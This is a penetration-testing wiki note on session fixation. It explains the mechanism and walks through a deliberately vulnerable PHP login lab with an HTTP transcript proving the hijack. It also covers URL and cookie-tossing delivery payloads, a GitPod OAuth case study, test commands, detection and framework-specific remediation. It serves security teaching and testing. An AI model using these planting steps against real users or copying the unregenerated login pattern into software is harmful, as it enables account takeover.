# Session Fixation

Session fixation inverts session theft: rather than stealing an identifier the victim already holds, the attacker plants an identifier they already know *before* the victim authenticates, and an application that fails to issue a fresh identifier at the moment of login silently promotes that planted value into a working credential for the victim's account.

> [!warning] Authorised use only
> A successful fixation proof gives you a live, authenticated session belonging to another human being — no password prompt, no second factor, no audit trail distinguishing you from them. Every action you take is attributed to the victim. Run this only against systems you have written authorisation to test, use two accounts you control (one "attacker", one "victim") rather than a real user, and destroy the captured identifier as soon as the screenshot is taken.

---

## Overview

The application's job at login is to answer one question: *which server-side record does this browser's identifier point at?* Fixation attacks the moment that answer changes. If the identifier before authentication and the identifier after authentication are the **same string**, then anyone who knew that string before the login now shares the authenticated session.

Two things have to be true for the classic attack to work, and it is worth separating them because defenders routinely fix the wrong one:

| Precondition | What it means | Is it required? |
| --- | --- | --- |
| **A. The attacker can put a chosen identifier into the victim's browser for the target origin** | Via a URL parameter the app honours, an XSS `document.cookie` write, a cookie tossed from a sibling subdomain, header injection, or a meta-refresh | Yes, in some form |
| **B. The application does not change the identifier at authentication** | The `Set-Cookie` on the login response is absent, or repeats the value the browser already sent | **Yes — this is the vulnerability** |
| **C. The application accepts identifiers it never issued ("session adoption")** | PHP with `session.use_strict_mode=0`, or any framework that treats an unknown ID as a new empty session under that name | **No** — convenient, but not required |

Condition C is the one everybody talks about and the one that is easiest to mitigate, which is why so many applications enable strict mode, declare fixation solved, and remain fully vulnerable. If the server refuses unknown identifiers, the attacker simply *requests the login page themselves*, receives a perfectly legitimate server-issued pre-authentication identifier, and plants **that**. Strict mode raises the effort from "invent a string" to "make one HTTP request". Only condition B is the actual defect, and only regeneration at the privilege transition removes it.

This is [CWE-384: Session Fixation](https://cwe.mitre.org/data/definitions/384.html), tested as **WSTG-SESS-03** in the OWASP Web Security Testing Guide. The technique was named by Mitja Kolšek in the 2002 ACROS paper *Session Fixation Vulnerability in Web-based Applications*, and the fix he proposed then — regenerate on authentication — is still the whole answer.

> [!note] Scope of this note
> [[Types-of-Session-Hijacking]] lists fixation as one route among nine; [[Session-Management-Vulnerabilities]] carries it as test case 3. **This note owns the mechanism, the delivery vectors, the regeneration semantics, and the proof.** Its mirror image — the attacker giving the victim *their own already-authenticated* session — is [[Session-Donation]], and the two are frequently confused. Cookie attribute reference stays in [[Cookie-Attributes]]; `SameSite` depth lives in [[SameSite-Cookie-Bypass]].

---

## How It Works

### The three-request shape

```text
1. Attacker  --> app :  GET /login                     <-- Set-Cookie: SID=S
2. Attacker  --> victim : any vector that makes the victim's browser hold SID=S
3. Victim    --> app :  POST /login (alice:hunter2)  with Cookie: SID=S
                        <-- 200 OK, NO new Set-Cookie   <-- the bug
4. Attacker  --> app :  GET /account  with Cookie: SID=S   <-- served as alice
```

Nothing in step 4 is anomalous from the server's point of view. The identifier is one it issued, it is bound to a genuine authenticated record, and it arrives inside a well-formed request. The application has no way to tell the two browsers apart, because it never gave them different names.

### The vulnerable code

Almost every instance reduces to a `session_start()`-equivalent followed by a write of the identity into the existing session:

```php
<?php
// login.php — VULNERABLE: the identifier the browser arrived with survives authentication
session_start();

if (($_POST['user'] ?? '') === 'alice' && ($_POST['pass'] ?? '') === 'hunter2') {
    $_SESSION['user'] = 'alice';        // identity written into the SAME session record
    echo "login ok\n";
}
echo "session_id: " . session_id() . "\n";
```

The fix is one line, in the right place — *after* credential verification and *before* the identity is written:

```php
<?php
// login_fixed.php — the old record is destroyed and a fresh identifier issued
session_start();

if (($_POST['user'] ?? '') === 'alice' && ($_POST['pass'] ?? '') === 'hunter2') {
    session_regenerate_id(true);        // true = delete the old server-side session file
    $_SESSION['user'] = 'alice';
    echo "login ok\n";
}
```

### PHP's strict mode, and why it is not the fix

The PHP manual documents `session.use_strict_mode` as defaulting to **`0`**, and describes it thus: *"specifies whether the module will use strict session id mode. If this mode is enabled, the module does not accept uninitialized session IDs. If an uninitialized session ID is sent from the browser, a new session ID is sent to the browser. Applications are protected from session fixation via session adoption with strict mode."* The manual adds that enabling it is "mandatory for general session security".

Run against the lab above with PHP 8.4.22, the difference is exactly as documented — and exactly as limited:

```text
# strict_mode=0, brand-new invented id
HTTP/1.1 200 OK
session_id: aaaa1111bbbb2222cccc3333dddd4444      <-- adopted verbatim
user: <anonymous>

# strict_mode=1, brand-new invented id
HTTP/1.1 200 OK
Set-Cookie: PHPSESSID=f0cad1f6402217453a45c491e18ccc1e; path=/
session_id: f0cad1f6402217453a45c491e18ccc1e      <-- invented value rejected, new one issued
user: <anonymous>

# strict_mode=1, an id that ALREADY has a server-side record
HTTP/1.1 200 OK
session_id: attackerchosen0000000000000abc        <-- accepted: it is "initialized"
user: <anonymous>
```

The third case is the whole point. Strict mode filters *uninitialised* identifiers only. An attacker who spends one request obtaining a real identifier gets past it, and the fixation attack continues unchanged. Treat strict mode as hardening, never as remediation.

### Delivery vectors for the planted identifier

| Vector | Mechanism | Precondition |
| --- | --- | --- |
| **URL parameter** | `https://target/?PHPSESSID=S`, `;jsessionid=S` in the path | App reads the identifier from the URL — `session.use_trans_sid=1`, or a hand-rolled `$_GET['sid']` |
| **XSS on the target origin** | `document.cookie = "SID=S; path=/"` | Any reflected or stored XSS in the origin; `HttpOnly` does **not** stop a *write* |
| **Cookie tossing from a sibling subdomain** | `blog.target.com` sets `Set-Cookie: SID=S; Domain=target.com; Path=/` | Control of, or XSS on, any subdomain — RFC 6265 §8.6 calls this "weak integrity" |
| **Non-secure origin on the same host** | `http://target/` sets a cookie the HTTPS origin will read back | Cookies are not isolated by scheme or port (RFC 6265 §8.5, "weak confidentiality") |
| **Response-header injection** | CRLF in a reflected value forges a `Set-Cookie` header | See [[CRLF-injection]] |
| **`<meta http-equiv="Set-Cookie">`** | Legacy HTML cookie setting | Removed from modern engines (Chrome 65+, Firefox); only relevant against old browsers |
| **Cookie-jar eviction** | Flood the origin with cookies until the legitimate one is evicted, then set yours | Noisy; per-domain cookie limits vary by engine |

Note the asymmetry that trips people up: `HttpOnly` prevents JavaScript from *reading* a cookie but does nothing to prevent script from *setting* one with the same name. Fixation only needs the write.

---

## Finding It

### The three-capture test

This is the whole check, and it takes two minutes. Capture the identifier at three moments and compare the strings:

1. **Before authentication** — load the login page in a clean profile.
2. **Immediately after a successful login.**
3. **After any privilege change** — role elevation, step-up MFA, "confirm your password" re-auth, switching to an admin context, or accepting a tenant invitation.

Any two of those being equal is a finding. The third is the one testers skip and the one that produces the highest-severity variants, because it converts a low-privilege session into an administrative one.

```bash
# 1. pre-auth identifier
curl -s -i -c jar.txt http://target/login | grep -i '^set-cookie'

# 2. authenticate, reusing the jar, and watch for a NEW Set-Cookie on the response
curl -s -i -b jar.txt -c jar.txt -d 'user=alice&pass=hunter2' http://target/login \
  | grep -iE '^(HTTP|set-cookie)'
```

**No `Set-Cookie` on the login response is itself the finding.** You do not need to reach step 4 to write it up; a login that does not re-issue the identifier cannot be regenerating.

### Testing adoption separately

Adoption tells you which vectors are available, not whether the bug exists:

```bash
# Does the server accept an identifier it never issued?
curl -s -i -b 'PHPSESSID=aaaa1111bbbb2222cccc3333dddd4444' http://target/ \
  | grep -iE '^set-cookie'
# No Set-Cookie in the response  -> adopted (strict mode off)
# Set-Cookie with a different id -> rejected (strict mode on) — but see the caveat above
```

### Where the identifier can be planted

- Look for the session name anywhere in a URL: `grep -oiE '(phpsessid|jsessionid|asp\.net_sessionid|sid|sessid)=[^&; ]+'` across proxy history and any exported HAR.
- Check whether the app honours a session identifier supplied as a query parameter even when it normally uses cookies — many frameworks accept both for "cookie-less client" support.
- Enumerate subdomains and note any that are third-party-hosted, user-content, or legacy. One XSS on `status.target.com` is a cookie-tossing primitive against `www.target.com` unless the session cookie carries the `__Host-` prefix.

### Source review

```bash
# PHP: a session_start() with no regeneration anywhere near the credential check
grep -rn "session_start" --include='*.php' . | head
grep -rn "session_regenerate_id" --include='*.php' .        # its ABSENCE is the finding

# Java / Kotlin
grep -rn "getSession(" --include='*.java' . | grep -v changeSessionId
grep -rn "changeSessionId\|invalidate()" --include='*.java' .

# Node / Express
grep -rn "req.session" --include='*.js' --include='*.ts' . | grep -i 'user\|login'
grep -rn "session.regenerate" --include='*.js' --include='*.ts' .

# Python / Django and Flask
grep -rn "cycle_key\|auth.login(" --include='*.py' .
```

A login handler that writes identity into the session without a regeneration call on the same path is the defect, regardless of what the cookie flags look like.

---

## Exploitation

### Verified end-to-end proof

The transcript below was produced against the vulnerable `login.php` above, on PHP 8.4.22 with `session.use_strict_mode=0`. `attackerchosen0000000000000abc` stands in for whatever value the attacker planted.

**Step 1 — the planted identifier is accepted, unauthenticated:**

```http
GET /whoami.php HTTP/1.1
Host: target
Cookie: PHPSESSID=attackerchosen0000000000000abc
```

```http
HTTP/1.1 200 OK
Content-type: text/plain;charset=UTF-8

session_id: attackerchosen0000000000000abc
user: <anonymous>
```

**Step 2 — the victim authenticates, carrying that identifier. Note the absent `Set-Cookie`:**

```http
POST /login.php HTTP/1.1
Host: target
Cookie: PHPSESSID=attackerchosen0000000000000abc
Content-Type: application/x-www-form-urlencoded

user=alice&pass=hunter2
```

```http
HTTP/1.1 200 OK
Content-type: text/plain;charset=UTF-8

login ok
session_id: attackerchosen0000000000000abc
```

**Step 3 — the attacker replays the value they chose in step 1 and is served as `alice`:**

```http
GET /whoami.php HTTP/1.1
Host: target
Cookie: PHPSESSID=attackerchosen0000000000000abc
```

```http
HTTP/1.1 200 OK

session_id: attackerchosen0000000000000abc
user: alice
```

**Step 4 — the same sequence against `login_fixed.php`, which calls `session_regenerate_id(true)`:**

```http
HTTP/1.1 200 OK
Set-Cookie: PHPSESSID=95f2be5117578a995b1340156c65dd5c; path=/

login ok
session_id: 95f2be5117578a995b1340156c65dd5c
```

Replaying the planted identifier now yields `user: <anonymous>` — the session still *exists* (strict mode is off, so it is adopted), but it holds nothing, because the authenticated state was moved to an identifier the attacker never saw.

### Delivering the identifier without XSS

A URL-borne identifier needs no injected script at all — just a link the victim clicks:

```text
https://target.example/login?PHPSESSID=attackerchosen0000000000000abc
```

Where the application only reads cookies, the sibling-subdomain route is the workhorse. A page on any subdomain — including one hosting user content, a status page, or a decommissioned marketing site — can set a cookie for the registrable parent:

```http
HTTP/1.1 200 OK
Set-Cookie: SID=attackerchosen0000000000000abc; Domain=target.example; Path=/
```

The browser will now send that cookie to `www.target.example`. Because cookies are not partitioned by scheme or port, the same works from a plain-HTTP service on the same host. If the target's cookie were named `__Host-SID`, none of this would be possible: the `__Host-` prefix, documented on MDN, requires `Secure`, `Path=/`, and **no** `Domain` attribute, which forbids subdomain writes entirely.

### Case study: cookie tossing hijacks an OAuth account-linking flow (Elliot Ward / Snyk, 2024)

The `Domain` toss above is the blunt version — overwrite the session everywhere. The refined
version adds the cookie's `Path` attribute as a second, sharper primitive: browsers send the
more path-specific cookie first, so an attacker can shadow the session on a **narrow path only**
(for example `/api/authorize`) while leaving the victim's real cookie untouched at `/`. The
victim's UI looks completely normal everywhere except the one endpoint the attacker cares about.

**Why `SameSite` and CSRF tokens do not help here.** Both defenses assume the write originates
cross-**site**; a subdomain toss is same-site by the spec's own definition, so `Lax` and `Strict`
both pass it through unaffected. Anti-CSRF tokens do complicate exploitation — a token minted for
the victim's real session fails validation against the tossed one — but plenty of JSON APIs skip
tokens entirely and rely on SOP/CORS instead, which block cross-origin *script* access, not a
cookie the browser attaches on its own.

**Why OAuth `state` and PKCE do not help either — and why that's not a bug in them.** Neither is
broken cryptographically. Both bind a callback to *the session that started the flow* — but after
a cookie toss, the attacker's tossed cookie **is** the session identity the server reads at the
callback. The victim's own browser initiates and completes a fully valid flow: `state` matches,
the code verifier matches, every check the OAuth spec asks for passes — the server just resolves
the completed flow to the wrong account. `state`/PKCE defend against a forged *cross-site* flow;
cookie tossing delivers a genuine, victim-driven flow under a forged *identity*. Orthogonal
threat models, not a defeated control.

**The GitPod case (CVE-2024-21583).** GitPod workspaces run on `*.gitpod.io` subdomains with
arbitrary JS execution by design — no XSS needed, just a workspace the attacker controls. The
researchers tossed the session cookie scoped narrowly to `/api/authorize` and
`/auth/bitbucket/callback`. The victim visits the workspace URL, notices nothing, and later links
a Git provider; the OAuth exchange runs under the attacker's session, and the victim's
Bitbucket/GitHub credentials end up bound to the *attacker's* GitPod account — from which the
attacker could create workspaces against any repository the victim had access to, including
pushing commits.

**Heuristic for review.** If any subdomain of the registrable domain runs untrusted code — by
design (customer-hosted content, PaaS workspaces) or via a self-XSS otherwise dismissed as
low-severity — and a state-changing or identity-binding endpoint reads a session cookie without
the `__Host-` prefix, treat that endpoint as attacker-addressable regardless of what `state` or
PKCE checks it performs.

### Escalation variants worth testing

- **Privilege-transition fixation.** The app regenerates at login but not when a user assumes an admin role, joins an organisation, or completes step-up authentication. Plant an identifier in a low-privilege session you legitimately control, then walk it through the transition.
- **Fixation through SSO.** The identifier is regenerated on the local login form but not on the IdP callback (`/oauth/callback`, `/saml/acs`). See [[OAuth-State-CSRF-and-Account-Linking]].
- **Fixation across "remember me".** Login regenerates the session cookie but reuses a long-lived persistent cookie that itself authenticates — see [[Testing-for-Vulnerable-Remember-Password]].
- **Fixation plus flow-order abuse.** Where a multi-step registration or checkout carries state in the session, a planted identifier lets the attacker observe or pre-seed that state; see [[Flow-Order-Bypass]] and [[Session-Puzzling]].

---

## Impact

| Aspect | Detail |
| --- | --- |
| Confidentiality | High — full read access to the victim's authenticated data for the life of the session |
| Integrity | High — every action the victim can perform, performed as them and logged as them |
| Authentication | Complete bypass; MFA is defeated because the attacker rides the session *after* the second factor was satisfied |
| Attribution | Application logs show the victim's account and (usually) only the victim's identity — forensics is actively misleading |
| Severity | High; **Critical** where the transition being skipped is a privilege elevation into an administrative role |
| Primary CWEs | [CWE-384](https://cwe.mitre.org/data/definitions/384.html), [CWE-472](https://cwe.mitre.org/data/definitions/472.html), [CWE-565](https://cwe.mitre.org/data/definitions/565.html) |
| OWASP WSTG | WSTG-SESS-03 |
| OWASP Top 10 | A07:2021 — Identification and Authentication Failures |

---

## Detection

Fixation produces no malformed request, so signature-based detection is hopeless. Every usable signal is about **identifier lifecycle** and must be emitted by the application itself.

### Log the transition, then alarm on its absence

Emit a structured event at every authentication and privilege change containing the old and new identifier hashes. Then the detection is trivial:

```text
auth.success  user=alice  sid_before=sha256:9f2c…  sid_after=sha256:9f2c…   <-- IDENTICAL: bug or attack
auth.success  user=bob    sid_before=sha256:41ae…  sid_after=sha256:c07d…   <-- correct
```

Never log raw identifiers — a log store full of live session tokens is a credential database. Hash them.

### Signals that indicate an attack rather than a latent bug

| Signal | Why it matters |
| --- | --- |
| A session identifier presented before it was ever issued by this server | Exactly the event PHP's strict mode suppresses silently — log it instead of only fixing it |
| One identifier used from two distinct client fingerprints (IP ASN, User-Agent, TLS JA3/JA4) within one session | The hallmark of a shared session: attacker and victim both driving it |
| A `Set-Cookie` for the session name originating from a subdomain host | Cookie tossing in progress |
| Requests carrying the session name as a **query parameter** | Either a fixation delivery attempt or a token-leakage bug; both are findings |
| Authenticated activity on an identifier whose first-seen timestamp predates the login by hours or days | The attacker parked the identifier and waited |

### Where detection legitimately fails

If the attacker plants a freshly obtained identifier and uses it from the same network as the victim, none of the fingerprint signals fire. This is why the control has to be preventive: the server must make the identifier the attacker knows worthless at the moment it starts to matter.

---

## Remediation

### 1. Regenerate at every privilege transition — the only real fix

"Regeneration" means three things together: issue a new identifier, **destroy the old server-side record**, and carry over only the data you intend to keep. Issuing a new cookie while leaving the old record alive merely creates two valid sessions.

| Stack | Call | Notes |
| --- | --- | --- |
| PHP | `session_regenerate_id(true)` | The `true` deletes the old session file; omitting it leaves the old identifier live |
| Django | `django.contrib.auth.login()` | Calls `request.session.cycle_key()` internally — do not hand-roll the session write |
| Django, on password change | `update_session_auth_hash(request, user)` | Documented to "rotate the session key so that a stolen session cookie will be invalidated" |
| Express (`express-session`) | `req.session.regenerate(cb)` | Documented as: "a new SID and `Session` instance will be initialized at `req.session`"; re-write user data inside the callback, then `req.session.save()` |
| Rails | `reset_session` | Then re-assign `session[:user_id]` |
| Java Servlet 3.1+ | `request.changeSessionId()` | Preserves attributes, changes the identifier; `invalidate()` + new session also works |
| Spring Security | Default `sessionFixation().changeSessionId()` | On by default for Servlet 3.1+ containers — do not disable it |
| ASP.NET Core Identity | `SignInManager.SignInAsync` | Issues a fresh authentication cookie; combine with the security stamp (below) |

Trigger points: successful login, MFA completion, password change, email change, role or tenant switch, impersonation start **and end**, and returning from an external identity provider.

### 2. Refuse identifiers the server did not issue

```ini
; php.ini — hardening, not remediation. Point 1 is remediation.
session.use_strict_mode  = 1     ; default is 0; reject uninitialised session IDs
session.use_only_cookies = 1     ; default is 1; never read the ID from the URL
session.use_trans_sid    = 0     ; default is 0; never rewrite URLs to carry the ID
session.cookie_httponly  = 1     ; default is 0
session.cookie_secure    = 1     ; default is 0
session.cookie_samesite  = "Lax" ; default is "" (unset)
session.sid_length            = 32   ; 32 chars ...
session.sid_bits_per_character = 4   ; ... at 4 bits each = 128 bits
```

### 3. Make the cookie unplantable from a sibling origin

```http
Set-Cookie: __Host-SID=<128-bit-value>; Secure; HttpOnly; SameSite=Lax; Path=/
```

Per MDN, a cookie whose name begins with `__Host-` is only accepted when it is `Secure`, has `Path=/`, and carries **no** `Domain` attribute — which structurally forbids a subdomain from writing it. This closes the cookie-tossing and plain-HTTP vectors that the `Secure` flag alone does not. `__Secure-` is the weaker sibling: it requires `Secure` but still permits a `Domain`.

### 4. Bind the session, carefully

Recording a coarse client fingerprint (User-Agent, IP `/24` or ASN) at issuance and rejecting the session when it changes raises the cost of using a shared identifier. Treat it as defence in depth with known false positives: mobile clients roam between networks constantly, and corporate egress pools rotate addresses. Binding to the full IP will generate support tickets; binding to nothing detects nothing.

### 5. Bound the window

Absolute session lifetime and idle timeout limit how long a planted-and-parked identifier stays interesting — see [[Logout-and-Session-Timeout-Testing]]. Combined with regeneration, an identifier the attacker planted has value only in the seconds before the victim logs in, and none afterwards.

### 6. Eliminate the URL as a carrier

Never accept a session identifier from a query parameter, a path segment (`;jsessionid=`), or a hidden form field. A URL-borne identifier leaks through `Referer`, browser history, proxy and CDN logs, and bookmarks shared over chat — and hands the attacker a one-click fixation vector.

---

## References

- [OWASP WSTG — 4.6.3 Testing for Session Fixation (WSTG-SESS-03)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/06-Session_Management_Testing/03-Testing_for_Session_Fixation)
- [OWASP Cheat Sheet — Session Management: Renew the Session ID After Any Privilege Level Change](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)
- [CWE-384 — Session Fixation](https://cwe.mitre.org/data/definitions/384.html)
- [Mitja Kolšek, ACROS Security — *Session Fixation Vulnerability in Web-based Applications* (2002)](https://www.acrossecurity.com/papers/session_fixation.pdf)
- [PHP Manual — Session runtime configuration (`session.use_strict_mode`, `session.use_only_cookies`)](https://www.php.net/manual/en/session.configuration.php)
- [PHP Manual — `session_regenerate_id()`](https://www.php.net/manual/en/function.session-regenerate-id.php)
- [RFC 6265 — HTTP State Management Mechanism, §8.5 Weak Confidentiality and §8.6 Weak Integrity](https://datatracker.ietf.org/doc/html/rfc6265#section-8.5)
- [MDN — `Set-Cookie`: cookie prefixes `__Host-` and `__Secure-`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie#cookie_prefixes)
- [Django documentation — `django.contrib.auth.login()` and session invalidation on password change](https://docs.djangoproject.com/en/5.2/topics/auth/default/#session-invalidation-on-password-change)
- Elliot Ward, *Hijacking OAuth flows via Cookie Tossing*, Snyk Labs, 2024 — CVE-2024-21583 (GitPod). <https://labs.snyk.io/resources/hijacking-oauth-flows-via-cookie-tossing/>
- [NVD — CVE-2024-21583](https://nvd.nist.gov/vuln/detail/CVE-2024-21583)

---

## Related

- [[Session-Donation]] — the mirror attack, where the attacker gives the victim an authenticated session instead of taking one.
- [[Types-of-Session-Hijacking]] — where fixation sits among the other routes to owning a session.
- [[Session-Management-Vulnerabilities]] — the fifteen-case test catalogue; fixation is case 3.
- [[Session-Management/Session-Management|Session Management]] — the underlying model of identifier issuance and storage.
- [[Cookie-Attributes]] — `Secure`, `HttpOnly`, `Domain` and `Path`, and what each does not protect.
- [[SameSite-Cookie-Bypass]] — the `SameSite` policy in depth, including why `Lax` does not stop a planted cookie.
- [[Logout-and-Session-Timeout-Testing]] — the other end of the lifecycle, and how long a planted identifier stays useful.
- [[Session-Token-Entropy-Testing]] — measuring whether an identifier could have been guessed rather than planted.
- [[Session-Puzzling]] — session state written by an unauthenticated flow and trusted by an authenticated one.
- [[Cross-Site-Scripting(XSS)]] — the delivery vector that can write a cookie regardless of `HttpOnly`.
- [[CRLF-injection]] — response-header injection as a `Set-Cookie` forging primitive.
- [[OAuth-State-CSRF-and-Account-Linking]] — federated login callbacks as an unregenerated privilege transition.
- [[Testing-for-Vulnerable-Remember-Password]] — persistent authentication cookies that survive a regenerated session.
- [[OAuth-Token-Leakage]] — what an attacker does with a hijacked flow once cookie tossing has redirected it to their identity.
